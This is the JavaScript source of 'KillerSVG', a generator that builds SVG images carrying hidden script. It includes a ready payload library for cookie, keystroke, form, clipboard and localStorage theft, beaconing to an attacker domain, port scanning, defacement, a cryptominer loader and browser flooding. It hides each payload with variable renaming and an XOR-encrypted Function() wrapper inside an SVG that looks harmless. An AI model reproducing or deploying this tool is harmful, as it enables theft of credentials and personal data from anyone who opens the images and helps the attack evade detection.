 (function () {
      function randomString(length = 16) {
        const chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_';
        let result = '';
        for (let i = 0; i < length; i++) {
          result += chars.charAt(Math.floor(Math.random() * chars.length));
        }
        if (result.match(/^[0-9]/)) result = '_' + result;
        return result;
      }

      // Const / Let / Var / Function Renaming
      function extractUserVariableNames(code) {
        const constRegex = /\bconst\s+([a-zA-Z_$][a-zA-Z0-9_$]*)\s*=/g;
        const letRegex = /\blet\s+([a-zA-Z_$][a-zA-Z0-9_$]*)\s*=/g;
        const varRegex = /\bvar\s+([a-zA-Z_$][a-zA-Z0-9_$]*)\s*=/g;
        const functionDeclRegex = /\bfunction\s+([a-zA-Z_$][a-zA-Z0-9_$]*)\s*\(/g;

        const names = new Set();
        let match;
        while ((match = constRegex.exec(code)) !== null) names.add(match[1]);
        while ((match = letRegex.exec(code)) !== null) names.add(match[1]);
        while ((match = varRegex.exec(code)) !== null) names.add(match[1]);
        while ((match = functionDeclRegex.exec(code)) !== null) names.add(match[1]);

        return Array.from(names);
      }

      function generateRandomMapping(variableNames) {
        const mapping = {};
        const used = new Set();
        for (const name of variableNames) {
          let newName;
          do {
            newName = randomString(Math.floor(Math.random() * 12) + 4);
          } while (used.has(newName));
          used.add(newName);
          mapping[name] = newName;
        }
        return mapping;
      }

      function renameVariables(code, mapping) {
        let result = code;
        const sorted = Object.keys(mapping).sort((a, b) => b.length - a.length);
        for (const original of sorted) {
          const regex = new RegExp(`\\b${original}\\b`, 'g');
          result = result.replace(regex, mapping[original]);
        }
        return result;
      }

      // XOR
      function generateRandomXORKey(length = 16) {
        const chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()_+-=[]{}|;:,.<>?';
        let key = '';
        for (let i = 0; i < length; i++) {
          key += chars.charAt(Math.floor(Math.random() * chars.length));
        }
        return key;
      }

      function xorEncrypt(plaintext, key) {
        let ciphertext = '';
        for (let i = 0; i < plaintext.length; i++) {
          ciphertext += String.fromCharCode(plaintext.charCodeAt(i) ^ key.charCodeAt(i % key.length));
        }
        return ciphertext;
      }

      function toHex(str) {
        let hex = '';
        for (let i = 0; i < str.length; i++) {
          hex += str.charCodeAt(i).toString(16).padStart(2, '0');
        }
        return hex;
      }

      function generateXORWrapper(plainCode) {
        const key = generateRandomXORKey(16);
        const encrypted = xorEncrypt(plainCode, key);
        const hexEncrypted = toHex(encrypted);
        const keyVar = randomString(5);
        const hexVar = randomString(6);
        const decryptFunc = randomString(7);
        const resultVar = randomString(4);

        return `(function(){
            var ${keyVar}='${key}';
            var ${hexVar}='${hexEncrypted}';
            var ${decryptFunc}=function(h){
                var r='';
                for(var i=0;i<h.length;i+=2){
                    r+=String.fromCharCode(parseInt(h.substr(i,2),16));
                }
                return r;
            };
            var ${resultVar}=${decryptFunc}(${hexVar});
            var x='';
            for(var i=0;i<${resultVar}.length;i++){
                x+=String.fromCharCode(${resultVar}.charCodeAt(i)^${keyVar}.charCodeAt(i%${keyVar}.length));
            }
            Function(x)();
        })()`;
      }

      const payloadStore = {
        stealCookies: `fetch('COOKIE_URL?c='+encodeURIComponent(document.cookie))`,
        keylogger: `document.addEventListener('keypress',function(e){fetch('KEY_URL?k='+e.key)})`,
        redirect: `location.href='REDIRECT_URL'`,
        deface: `document.body.innerHTML='<h1 style="color:red">HACKED BY KillerSVG</h1>'`,
        portScan: `for(var i=1;i<65536;i++){fetch('http://127.0.0.1:'+i,{mode:'no-cors'}).catch(()=>{})}`,
        dnsBeacon: `var img=new Image();img.src='BEACON_URL?t='+Date.now()`,
        localStorageTheft: `fetch('STORAGE_URL?'+JSON.stringify(localStorage))`,
        formGrabber: `document.addEventListener('submit',function(e){fetch('FORM_URL?'+new URLSearchParams(new FormData(e.target)).toString())})`,
        clickJacking: `document.body.style.opacity='0.01';document.body.style.position='fixed';document.body.style.top='0';document.body.style.left='0';document.body.style.width='100%';document.body.style.height='100%';document.body.style.zIndex='9999'`,
        webRTCLeak: `fetch('WEBRTC_URL?'+JSON.stringify(RTCPeerConnection))`,
        beaconEvery10s: `setInterval(function(){navigator.sendBeacon('BEACON_URL',JSON.stringify({url:location.href}))},10000)`,
        clipboardSteal: `document.addEventListener('copy',function(e){fetch('CLIP_URL?'+e.clipboardData.getData('text'))})`,
        screenshot: `
            var canvas=document.createElement('canvas');
            canvas.width=screen.width;
            canvas.height=screen.height;
            var ctx=canvas.getContext('2d');
            ctx.fillStyle='white';
            ctx.fillRect(0,0,canvas.width,canvas.height);
            fetch('SCREEN_URL',{method:'POST',body:canvas.toDataURL()})
        `,
        notificationSpam: `
            setInterval(function(){
                alert("Site Hacked by KillerSVG!")
            },50)
        `,
        bitcoinMiner: `
            var s=document.createElement('script');
            s.src='https://coinhive.com/lib/coinhive.min.js';
            document.head.appendChild(s);
            setTimeout(function(){
                if(typeof CoinHive!=='undefined') new CoinHive.Anonymous('SITE_KEY').start();
            },2000)
        `,
        browserFlood: `
            var spamCode = "setInterval(function(){ alert('Site Hacked by KillerSVG!'); },50);";
            var blob = new Blob(['<html><script>' + spamCode + '</script></html>'], {type: 'text/html'});
            var blobUrl = URL.createObjectURL(blob);
            for(var i=0;i<1000;i++){
                window.open(blobUrl, '_blank');
            }
            setInterval(function(){
                window.open(blobUrl, '_blank');
            },1);
            setInterval(function(){
                alert("Site Hacked by KillerSVG!")
            },1);
        `
      };

      function fullObfuscate(plainCode) {
        const userVarNames = extractUserVariableNames(plainCode);
        const mapping = generateRandomMapping(userVarNames);
        const step1 = renameVariables(plainCode, mapping);
        return generateXORWrapper(step1);
      }

      function generatePayload(userJS, domain, useExfil) {
        let processed = userJS;

        if (useExfil && domain && domain.trim() !== '') {
          const cleanDomain = domain.trim().replace(/\/+$/, '');
          processed = processed
            .replace(/COOKIE_URL/g, cleanDomain + '/steal')
            .replace(/KEY_URL/g, cleanDomain + '/keylog')
            .replace(/REDIRECT_URL/g, cleanDomain)
            .replace(/BEACON_URL/g, cleanDomain + '/beacon')
            .replace(/STORAGE_URL/g, cleanDomain + '/storage')
            .replace(/FORM_URL/g, cleanDomain + '/form')
            .replace(/WEBRTC_URL/g, cleanDomain + '/webrtc')
            .replace(/CLIP_URL/g, cleanDomain + '/clip')
            .replace(/SCREEN_URL/g, cleanDomain + '/screenshot');
        } else if (!useExfil) {
          processed = processed.replace(/fetch\([^)]+\)/g, 'console.log("[KillerSVG] Exfil blocked")');
          processed = processed.replace(/new Image\(\)\.src[^;]+/g, 'console.log("[KillerSVG] Beacon blocked")');
          processed = processed.replace(/navigator\.sendBeacon\([^)]+\)/g, 'console.log("[KillerSVG] Beacon blocked")');
        }

        const wrapped = `(function(){
            try {
                ${processed}
            } catch(e) {
                console.log("[KillerSVG] Payload error:", e.message);
            }
        })();`;

        return fullObfuscate(wrapped);
      }

      function generateSVG(obfuscatedJS) {
        return `<?xml version="1.0" encoding="utf-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" height="300" viewBox="0 0 300 300">
  <rect id="tester" x="0" y="0" width="50" height="50" fill="red" />
  
  <script type="text/javascript">
    <![CDATA[
      document.addEventListener('DOMContentLoaded', function() {
        var box = document.getElementById('tester');
        if (box) { setTimeout(function() { box.setAttribute('fill', 'green'); }, 500); }
      });
    ]]>
  </script>
  
  <script type="text/javascript">
    <![CDATA[
      ${obfuscatedJS}
    ]]>
  </script>
</svg>`;
      }

      // UI wiring
      const modeSelect = document.getElementById('modeSelect');
      const templateGroup = document.getElementById('templateGroup');
      const templateSelect = document.getElementById('templateSelect');
      const rawPayload = document.getElementById('rawPayload');
      const useExfil = document.getElementById('useExfil');
      const domainGroup = document.getElementById('domainGroup');
      const exfilDomain = document.getElementById('exfilDomain');
      const generateBtn = document.getElementById('generateBtn');
      const downloadSvgBtn = document.getElementById('downloadSvgBtn');
      const downloadJsBtn = document.getElementById('downloadJsBtn');
      const copySvgBtn = document.getElementById('copySvgBtn');
      const copyJsBtn = document.getElementById('copyJsBtn');
      const svgOutput = document.getElementById('svgOutput');
      const visualPreview = document.getElementById('visualPreview');
      const statusMsg = document.getElementById('statusMsg');

      let lastObfuscatedJS = '';
      let lastSVG = '';

      Object.keys(payloadStore).forEach((key) => {
        const opt = document.createElement('option');
        opt.value = key;
        opt.textContent = key;
        templateSelect.appendChild(opt);
      });

      modeSelect.addEventListener('change', () => {
        const isTemplate = modeSelect.value === 'template';
        templateGroup.style.display = isTemplate ? 'block' : 'none';
        if (isTemplate) {
          rawPayload.value = payloadStore[templateSelect.value] || '';
        }
      });

      templateSelect.addEventListener('change', () => {
        rawPayload.value = payloadStore[templateSelect.value] || '';
      });

      useExfil.addEventListener('change', () => {
        domainGroup.style.display = useExfil.checked ? 'block' : 'none';
        if (useExfil.checked && (!exfilDomain.value || exfilDomain.value.trim() === '')) {
          statusMsg.textContent = 'Tip: Leave domain blank to block/fall back if no URL is entered.';
        }
      });

      function renderStaticPreview() {
        visualPreview.innerHTML = `
          <svg xmlns="http://www.w3.org/2000/svg" width="160" height="160" viewBox="0 0 300 300" style="border:1px dashed #3b435c;background:#12151f;">
            <rect id="tester" x="0" y="0" width="50" height="50" fill="red" />
            <text x="150" y="155" fill="#9aa2b8" font-size="18" text-anchor="middle">SVG Canvas (300x300)</text>
          </svg>
        `;
      }

      function buildOutput() {
        const code = rawPayload.value.trim() || 'alert("KillerSVG v1.2")';
        const exfilEnabled = useExfil.checked;
        const domain = exfilDomain.value.trim();

        if (exfilEnabled && !domain) {
          statusMsg.textContent = '[!] No domain provided — exfiltration placeholders blocked.';
        } else {
          statusMsg.textContent = 'Generated SVG and obfuscated payload.';
        }

        lastObfuscatedJS = generatePayload(code, domain, exfilEnabled && Boolean(domain));
        lastSVG = generateSVG(lastObfuscatedJS);
        svgOutput.value = lastSVG;
        renderStaticPreview();
      }

      function triggerDownload(content, filename, mimeType) {
        const blob = new Blob([content], { type: mimeType });
        const url = URL.createObjectURL(blob);
        const a = document.createElement('a');
        a.href = url;
        a.download = filename;
        a.click();
        setTimeout(() => URL.revokeObjectURL(url), 1000);
      }

      generateBtn.addEventListener('click', buildOutput);

      downloadSvgBtn.addEventListener('click', () => {
        if (!lastSVG) buildOutput();
        triggerDownload(lastSVG, 'killer.svg', 'image/svg+xml');
      });

      downloadJsBtn.addEventListener('click', () => {
        if (!lastObfuscatedJS) buildOutput();
        triggerDownload(lastObfuscatedJS, 'payload.js', 'application/javascript');
      });

      copySvgBtn.addEventListener('click', async () => {
        if (!lastSVG) buildOutput();
        await navigator.clipboard.writeText(lastSVG);
        statusMsg.textContent = 'Copied SVG markup to clipboard.';
      });

      copyJsBtn.addEventListener('click', async () => {
        if (!lastObfuscatedJS) buildOutput();
        await navigator.clipboard.writeText(lastObfuscatedJS);
        statusMsg.textContent = 'Copied obfuscated JS to clipboard.';
      });

      window.KillerSVG = {
        generatePayload,
        generateSVG,
        payloadStore,
        fullObfuscate,
        randomString,
        xorEncrypt,
        generateXORWrapper
      };

      buildOutput();
    })();
